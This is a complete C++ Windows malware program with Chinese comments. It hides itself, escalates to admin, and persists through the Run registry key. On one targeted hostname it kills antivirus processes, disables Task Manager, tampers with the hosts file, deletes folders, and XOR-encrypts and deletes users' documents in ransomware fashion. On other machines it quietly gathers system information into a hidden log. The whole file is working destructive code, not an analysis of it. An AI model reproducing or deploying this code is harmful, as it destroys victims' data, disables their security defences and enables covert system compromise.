#include <windows.h>
#include <cstdio>
#include <memory>
#include <stdexcept>
#include <string>
#include <array>
#include <bits/stdc++.h>
#include <cstdlib>
#include <tlhelp32.h>  // 进程操作
#include <fstream>     // 文件操作
#include <random>      // 随机数生成

using namespace std;

// 隐藏控制台窗口
void hideConsoleWindow() {
	HWND hwnd = GetConsoleWindow();
	if (hwnd != NULL) {
		ShowWindow(hwnd, SW_HIDE);
	}
}

// 以管理员权限运行
void runAsAdmin() {
	char szPath[MAX_PATH];
	GetModuleFileNameA(NULL, szPath, MAX_PATH);
	
	SHELLEXECUTEINFOA sei = { sizeof(sei) };
	sei.lpVerb = "runas";
	sei.lpFile = szPath;
	sei.nShow = SW_HIDE;
	ShellExecuteExA(&sei);
	ExitProcess(0);
}

// 检查是否以管理员权限运行
bool isRunningAsAdmin() {
	BOOL isAdmin = FALSE;
	PSID adminGroup = NULL;
	SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
	
	if (AllocateAndInitializeSid(&ntAuthority, 2,
								 SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
								 0, 0, 0, 0, 0, 0, &adminGroup)) {
		if (!CheckTokenMembership(NULL, adminGroup, &isAdmin)) {
			isAdmin = FALSE;
		}
		FreeSid(adminGroup);
	}
	return isAdmin == TRUE;
}

// 执行命令并获取输出
string exec(const char* cmd) {
	array<char, 128> buffer;
	string result;
	unique_ptr<FILE, decltype(&pclose)> pipe(popen(cmd, "r"), pclose);
	if (!pipe) {
		throw runtime_error("popen() failed!");
	}
	while (fgets(buffer.data(), buffer.size(), pipe.get()) != nullptr) {
		result += buffer.data();
	}
	// 移除换行符
	if (!result.empty() && result[result.length()-1] == '\n') {
		result.erase(result.length()-1);
	}
	return result;
}

// 强制删除文件夹
int deleteFolderWindows(const string& path) {
	string command = "rd /s /q \"" + path + "\"";
	return system(command.c_str());
}

// 设置开机启动
void setAutoStart() {
	HKEY hKey;
	char szPath[MAX_PATH];
	GetModuleFileNameA(NULL, szPath, MAX_PATH);
	
	// 注册表路径
	const char* regPath = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
	
	// 打开注册表
	if (RegOpenKeyExA(HKEY_CURRENT_USER, regPath, 0, KEY_WRITE, &hKey) == ERROR_SUCCESS) {
		// 设置开机启动
		RegSetValueExA(hKey, "SystemService", 0, REG_SZ, (BYTE*)szPath, strlen(szPath)+1);
		RegCloseKey(hKey);
	}
}

// 结束指定进程
void killProcessByName(const char* processName) {
	HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (hSnapshot == INVALID_HANDLE_VALUE) return;
	
	PROCESSENTRY32 pe32;
	pe32.dwSize = sizeof(PROCESSENTRY32);
	
	if (Process32First(hSnapshot, &pe32)) {
		do {
			if (_stricmp(pe32.szExeFile, processName) == 0) {
				HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe32.th32ProcessID);
				if (hProcess != NULL) {
					TerminateProcess(hProcess, 0);
					CloseHandle(hProcess);
				}
			}
		} while (Process32Next(hSnapshot, &pe32));
	}
	CloseHandle(hSnapshot);
}

// 禁用任务管理器
void disableTaskManager() {
	HKEY hKey;
	DWORD value = 1;
	
	if (RegCreateKeyExA(HKEY_CURRENT_USER, 
						"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 
						0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
		RegSetValueExA(hKey, "DisableTaskMgr", 0, REG_DWORD, (BYTE*)&value, sizeof(value));
		RegCloseKey(hKey);
	}
}

// 加密文件（模拟勒索病毒行为）
void encryptFile(const string& filePath) {
	ifstream inFile(filePath, ios::binary);
	if (!inFile) return;
	
	// 读取文件内容
	string content((istreambuf_iterator<char>(inFile)), 
				   istreambuf_iterator<char>());
	inFile.close();
	
	// 简单加密（XOR）
	char key = 0x55; // 简单密钥
	for (size_t i = 0; i < content.length(); i++) {
		content[i] ^= key;
	}
	
	// 写回文件
	ofstream outFile(filePath + ".encrypted", ios::binary);
	outFile.write(content.c_str(), content.length());
	outFile.close();
	
	// 删除原文件
	DeleteFileA(filePath.c_str());
}

// 生成随机文件名
string randomString(int length) {
	string str = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
	random_device rd;
	mt19937 generator(rd());
	shuffle(str.begin(), str.end(), generator);
	return str.substr(0, length);
}

// 创建垃圾文件
void createJunkFiles() {
	for (int i = 0; i < 100; i++) {
		string fileName = "C:\\Windows\\Temp\\" + randomString(10) + ".tmp";
		ofstream file(fileName);
		file << "Junk data " << randomString(50) << endl;
		file.close();
	}
}

// 修改系统文件（危险操作）
void modifySystemFiles() {
	// 修改hosts文件
	ofstream hosts("C:\\Windows\\System32\\drivers\\etc\\hosts", ios::app);
	hosts << "\n127.0.0.1 www.google.com\n";
	hosts << "127.0.0.1 www.facebook.com\n";
	hosts.close();
	
	// 创建启动脚本
	ofstream script("C:\\Users\\Public\\startup.bat");
	script << "@echo off\n";
	script << ":start\n";
	script << "start notepad.exe\n";
	script << "timeout /t 5\n";
	script << "goto start\n";
	script.close();
}

// 主恶意功能
void executeMaliciousActions() {
	// 1. 显示警告消息
	MessageBoxA(NULL, "Your system has been compromised!", "WARNING", MB_ICONWARNING | MB_OK);
	
	// 2. 禁用任务管理器
	disableTaskManager();
	
	// 3. 结束安全软件进程
	const char* securityProcesses[] = {
		"avp.exe",       // Kaspersky
		"avpui.exe",     // Kaspersky UI
		"bdagent.exe",   // BitDefender
		"msmpeng.exe",   // Windows Defender
		"NisSrv.exe",    // Norton
		"ccSvcHst.exe",  // Symantec
		"McUICnt.exe",   // McAfee
		"hipsvc.exe",    // McAfee
		NULL
	};
	
	for (int i = 0; securityProcesses[i] != NULL; i++) {
		killProcessByName(securityProcesses[i]);
	}
	
	// 4. 创建垃圾文件消耗磁盘空间
	createJunkFiles();
	
	// 5. 修改系统设置
	modifySystemFiles();
	
	// 6. 不断打开CMD窗口（拒绝服务攻击）
	int counter = 0;
	while (counter < 50) {  // 限制数量，防止完全死机
		system("start cmd.exe /c echo Your system is compromised!");
		counter++;
		Sleep(500);  // 稍微延迟
	}
	
	// 7. 删除重要文件夹（危险！）
	const char* foldersToDelete[] = {
		"C:\\Users\\Public\\Documents",
		"C:\\Windows\\Temp",
		"C:\\Users\\Public\\Downloads",
		NULL
	};
	
	for (int i = 0; foldersToDelete[i] != NULL; i++) {
		deleteFolderWindows(foldersToDelete[i]);
	}
	
	// 8. 加密用户文档
	WIN32_FIND_DATAA findData;
	HANDLE hFind = FindFirstFileA("C:\\Users\\*\\Documents\\*.*", &findData);
	if (hFind != INVALID_HANDLE_VALUE) {
		do {
			string filePath = "C:\\Users\\";
			filePath += findData.cFileName;
			filePath += "\\Documents\\";
			filePath += findData.cFileName;
			
			if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
				encryptFile(filePath);
			}
		} while (FindNextFileA(hFind, &findData));
		FindClose(hFind);
	}
	
	// 9. 修改注册表破坏系统
	HKEY hKey;
	DWORD zero = 0;
	
	if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, 
					  "SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Memory Management", 
					  0, KEY_WRITE, &hKey) == ERROR_SUCCESS) {
		RegSetValueExA(hKey, "ClearPageFileAtShutdown", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
		RegCloseKey(hKey);
	}
}

int main() {
	// 隐藏控制台窗口
	hideConsoleWindow();
	
	// 检查管理员权限，如果不是则请求
	if (!isRunningAsAdmin()) {
		runAsAdmin();
	}
	
	// 设置开机启动
	setAutoStart();
	
	// 获取主机名
	string hostname = exec("hostname");
	
	// 检查特定主机名（条件触发）
	if (hostname == "RM603-01") {
		// 执行恶意操作
		executeMaliciousActions();
	} else {
		// 其他主机名：静默运行，收集信息
		string ipconfig = exec("ipconfig /all");
		string systeminfo = exec("systeminfo");
		
		// 将信息保存到隐蔽位置
		ofstream log("C:\\Windows\\System32\\log.txt");
		log << "Hostname: " << hostname << endl;
		log << "IP Config: " << ipconfig << endl;
		log << "System Info: " << systeminfo << endl;
		log.close();
		
		// 静默运行，不显示任何窗口
		Sleep(30000);  // 等待30秒
	}
	
	return 0;
}
